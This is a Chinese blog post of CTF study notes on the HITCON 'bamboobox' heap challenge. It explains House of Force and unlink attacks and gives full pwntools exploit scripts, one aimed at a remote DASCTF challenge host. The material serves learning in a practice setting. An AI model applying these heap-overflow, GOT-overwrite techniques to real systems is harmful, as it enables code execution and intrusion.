---
title: "hitcontrainingbamboobox"
date: 2026-12-04 10:23:13
categories:
  - "题目复现"
  - "HITCON"
tags: ["unsorted-bin", "unlink", "HouseOfForce", "glibc2.23"]
---

<!-- 本文件由 tools/sync_notes.py 生成，请勿手动编辑；改 notes/ 里的源笔记后重新同步 -->
<!-- sync-source: notes/external/typora-pwn/pwn题目.md#15 -->
house of  force类型的题目

![image-20261128184151769](/pwn-notes/images/notes/image-20261128184151769.png)

![image-20261128182929847](/pwn-notes/images/notes/image-20261128182929847.png)

后门函数

![image-20261128182448124](/pwn-notes/images/notes/image-20261128182448124.png)

show：

![image-20261128183140735](/pwn-notes/images/notes/image-20261128183140735.png)

add函数：

![image-20261128183434710](/pwn-notes/images/notes/image-20261128183434710.png)

itemlist 存大小，unk_6020C8 存指向 chunk 的指针



change函数：

![image-20261128183912032](/pwn-notes/images/notes/image-20261128183912032.png)

这里应该是存在堆溢出，写入的字节数没有限制

remove函数

![image-20261128184049017](/pwn-notes/images/notes/image-20261128184049017.png)

都清零了

所以malloc.size=target-0x20-old_top

![image-20261128191816771](/pwn-notes/images/notes/image-20261128191816771.png)

申请一个0x20堆块

goodbye:0x4008b1

old_top=0x2a33f050

所以需要修改的大小是

0x4008b1-0x20-0x2a33f050=-0x29f3e7bf

原来不是直接修改top_chunk的size大小，而是将topchunk的size改成极大之后，再次申请计算过后的大小，之后再次申请就是目标地址

pay=b'a'*0x28+p64(0xffffffffffffffff)

![image-20261128193114899](/pwn-notes/images/notes/image-20261128193114899.png)

算错了

![image-20261128194642574](/pwn-notes/images/notes/image-20261128194642574.png)

![image-20261128194834427](/pwn-notes/images/notes/image-20261128194834427.png)

0x3fe8f018-0x20-0x3fe8f050=-0x58

![image-20261128195622071](/pwn-notes/images/notes/image-20261128195622071.png)

这个是修改完之后的

![image-20261128195755603](/pwn-notes/images/notes/image-20261128195755603.png)

可以看到确实是将top_chunk改到了那个指针哪里

然后的话就直接修改相关指针就可以

![image-20261128200042506](/pwn-notes/images/notes/image-20261128200042506.png)

接下来直接退出就可以

![image-20261128200805607](/pwn-notes/images/notes/image-20261128200805607.png)

```python
from pwn import*
p=process('./pwn')
#gdb.attach(p)
def add(size, name):
    p.sendlineafter(b'Your choice:', b'2')
    p.sendlineafter(b'length of item name:', str(size).encode())
    p.sendafter(b'name of item:', name)

def edit(idx, size, name):
    p.sendlineafter(b'Your choice:', b'3')
    p.sendlineafter(b'index of item:', str(idx).encode())
    p.sendlineafter(b'length of item name:', str(size).encode())
    p.sendafter(b'new name of the item:', name)

def bye():
    p.sendlineafter(b'Your choice:', b'5')
    
add(0x20,b'a')
pay=b'a'*0x28+p64(0xffffffffffffffff)
edit(0,0x30,pay)
add(-0x58,b'b')
add(0x10,p64(0x400d49)*2)

#pause()
p.interactive()
```

第二种解法：

unlink

完蛋，那个unlink咋玩来着好像忘了

所以说这个就只是适合双链表，所以主要就在unsortedbin，

![image-20261130171724382](/pwn-notes/images/notes/image-20261130171724382.png)

除了一开始的那个0x20是那个存指针的，之后的就是创建的三个0x80大小的堆块

![image-20261130171958392](/pwn-notes/images/notes/image-20261130171958392.png)

之后就是需要通过堆溢出来伪造堆块

![image-20261130172156397](/pwn-notes/images/notes/image-20261130172156397.png)

这个就是伪造的堆块

![image-20261130173132894](/pwn-notes/images/notes/image-20261130173132894.png)

![image-20261130173339412](/pwn-notes/images/notes/image-20261130173339412.png)

因为这里存的是0x30，也就是说已经将伪造的堆块写进去了

这里free的是chunk1之后的话查看其pre_size字段，之后的话看是0前面堆块空闲，之后向后合并，由于计算好的fake_chunk大小size所以之后的话，直接就可以进入unsoretdbin

那么在寻找相关的size到头部之后，需要通过什么检查？还有就是怎么构造的？

![image-20261130185834369](/pwn-notes/images/notes/image-20261130185834369.png)

关键应该是fd和bk

![image-20261130190546005](/pwn-notes/images/notes/image-20261130190546005.png)

需要通过这两个检查，所以将其fd和bk写成自己就可以（好吧，这原来是house of enginer,这听着就像是伪造堆块，然后向后合并，泄露数据吗？）

然后通过检查，合并效果呢？

接下来就是摘链赋值

![image-20261130193731881](/pwn-notes/images/notes/image-20261130193731881.png)

这个就是摘链的效果，指向bss段地址了，我去有点难理解

然后就是现在item0指向的是0x6020b0,之后的话，会从这里开始写，但是chun0的开头是0x6020c8所以填充0x18字节之后将atoi_got写入chnk0的

神了，看晕了

第一次：

![image-20261201153615188](/pwn-notes/images/notes/image-20261201153615188.png)

要修改的地方：

忘了要修改的地方在怎么找了

别急，要修改的是exit,sb根本不是

![image-20261201154244677](/pwn-notes/images/notes/image-20261201154244677.png)

![image-20261201154322076](/pwn-notes/images/notes/image-20261201154322076.png)

![image-20261201154404162](/pwn-notes/images/notes/image-20261201154404162.png)

目标：

0x32c0f018 old=0x32c0f040

ma=0x32c0f018 -0x20-0x32c0f040=-0x48

![image-20261201155024000](/pwn-notes/images/notes/image-20261201155024000.png)

![image-20261201155146965](/pwn-notes/images/notes/image-20261201155146965.png)

申请完-0x48之后

![image-20261201155513410](/pwn-notes/images/notes/image-20261201155513410.png)

你在干啥？

不是，仔细看看现在的topchunk的地址

![image-20261201184406505](/pwn-notes/images/notes/image-20261201184406505.png)

可以看到起始已经到堆块头部了

这里硬改的话肯定不可以的，所以就应该先申请一个堆块

![image-20261201190426850](/pwn-notes/images/notes/image-20261201190426850.png)

哦，居然还有新top的指针不合法，

就是你开始申请的太小了，导致后面从新top_chunk切割的时候，剩下的top——chunk不够了

就不从top_chunk切了

这是一开始申请0x10大小的

![image-20261201191105553](/pwn-notes/images/notes/image-20261201191105553.png)

如果修改为一开始申请0x20大小的重新计算

![image-20261201191245054](/pwn-notes/images/notes/image-20261201191245054.png)

![image-20261201191342926](/pwn-notes/images/notes/image-20261201191342926.png)

-0x58

![image-20261201192119104](/pwn-notes/images/notes/image-20261201192119104.png)

修改好了

所以从top_chunk里面切的话，就是需要切剩下的大于Min_size=0x20

可是一开始的申请0x10之后topchunk只剩下0x38之后，申请0x10 实际分配0x20就只剩下0x18<0x20

所以走的不是切割top_chunk

所以此时就需要把一开始申请的调大一点

#### unlink 2 

![image-20261202153549706](/pwn-notes/images/notes/image-20261202153549706.png)

![image-20261202154319335](/pwn-notes/images/notes/image-20261202154319335.png)

空闲块摘下，应该是这个堆块就在unsoretdbin中了

所以现在的话是因为在chunk1前面0x80大小的地方伪造的堆块，然后又要将其脱链，所以要检查的就是脱链的堆块头部，也就是mallOc的用户区，然后的话0x6020c8就是一开始申请的堆块的用户区，所以检查的也是他，所以填的就是它

如果就只是正常的在unsoretdbin

![image-20261202191850303](/pwn-notes/images/notes/image-20261202191850303.png)

可以看到此时的chunk1的size的pre_innuse位也是0，就标志着前面的堆块已经被释放了

如果此时再释放一下chunk1

![image-20261202192311794](/pwn-notes/images/notes/image-20261202192311794.png)

可以看到此时释放的chunk1的fd和bk都是指向chunk1满足脱链条件，然后脱链之后

也就是如果将chunk2脱链之后的话，那么其fd和bk的值依旧是c0020，只不过大小变了，可是chunk2的前面是top_chunk所以，应该是整体又从新填入top_chunk中

![image-20261202193003438](/pwn-notes/images/notes/image-20261202193003438.png)

行吧，相当于就是在了解一下unlink

然后再次回到ptr 所以这个指针还是很有必要的，通过unlink检查

看一下fake_chunk的fd和bk的相关构造方法

fd->bk=p    p=*ptr    *(ptr-0x18+0x18)=p   所以fd就是 ptr-0x18         同里  bk=ptr-0x10

![image-20261202194228397](/pwn-notes/images/notes/image-20261202194228397.png)

伪造的堆块，之后free(1)

![image-20261202194732980](/pwn-notes/images/notes/image-20261202194732980.png)

也就是说现在的item.list指向的是0x6020b0

当然现在修改的地方就是bss段上了

我们可以让他重新指回0x6020c8

因为可以接着泄露数据，就是将相关地址，因为他本来就是chunk0的数据区

![image-20261202200206074](/pwn-notes/images/notes/image-20261202200206074.png)

atoi的got表地址

![image-20261202201039685](/pwn-notes/images/notes/image-20261202201039685.png)

居然连这个也能忘吗

![image-20261202201551824](/pwn-notes/images/notes/image-20261202201551824.png)

现在已经改回来了

![image-20261202202502338](/pwn-notes/images/notes/image-20261202202502338.png)

![image-20261202202833789](/pwn-notes/images/notes/image-20261202202833789.png)

![image-20261202203448927](/pwn-notes/images/notes/image-20261202203448927.png)

泄露完了

之后计算libc基址

![image-20261202204126243](/pwn-notes/images/notes/image-20261202204126243.png)

ok之后，应该是修改atoi_got

那么直接修改就可以

所以说直接修改的就是got表里面的数据

```python
from pwn import*
#p=process('./pwn')
p=remote("6b589000f5534e949da43a3c.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="6b589000f5534e949da43a3c.tcp-ctf2.dasctf.com")
libc=ELF('./2.23-0ubuntu3_amd64/libc-2.23.so')
elf=ELF('./pwn')

atoi_got=elf.got['atoi']
#print(atoi_got)
#pause()
context.log_level='debug'
#p=remote("36245233739d1bd633e3e05e.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="36245233739d1bd633e3e05e.tcp-ctf2.dasctf.com")
#gdb.attach(p)
def add(size,con):
    p.recvuntil(b':')
    p.sendline(b'2')
    p.recvuntil(b':')
    p.sendline(str(size).encode())
    p.recvuntil(b':')
    p.sendline(con)
def change(index,size,con):
    p.recvuntil(b':')
    p.sendline(b'3')
    p.recvuntil(b':')
    p.sendline(str(index).encode())
    p.recvuntil(b':')
    p.sendline(str(size).encode())
    p.recvuntil(b':')
    p.sendline(con)
def dele(index):
    p.recvuntil(b':')
    p.sendline(b'4')
    p.recvuntil(b':')
    p.sendline(str(index).encode())
def show():
    p.recvuntil(b':')
    p.sendline(b'1')
add(0x80,b'a')
add(0x80,b'b')
add(0x80,b'c')

ptr=0x6020c8

fake=p64(0)+p64(0x81)
fake+=p64(ptr-0x18)+p64(ptr-0x10)
fake+=b'a'*0x60
fake+=p64(0x80)+p64(0x90)

change(0,0x90,fake)
dele(1)
change(0,0x20,p64(0)*3+p64(atoi_got))
show()
p.recvuntil(b'0 : ')
addr=u64(p.recv(6).ljust(8,b'\x00'))
#print(addr)
libc_addr=addr-libc.symbols['atoi']
system=libc_addr+libc.symbols['system']
change(0,0x10,p64(system))
p.interactive()

```

算了，反正本地通了

<!-- sync-hash: 4de3da9b20ed68fe37218f94e3599e11dd0c35c1f73b71a5aff67a35d99dc66c -->
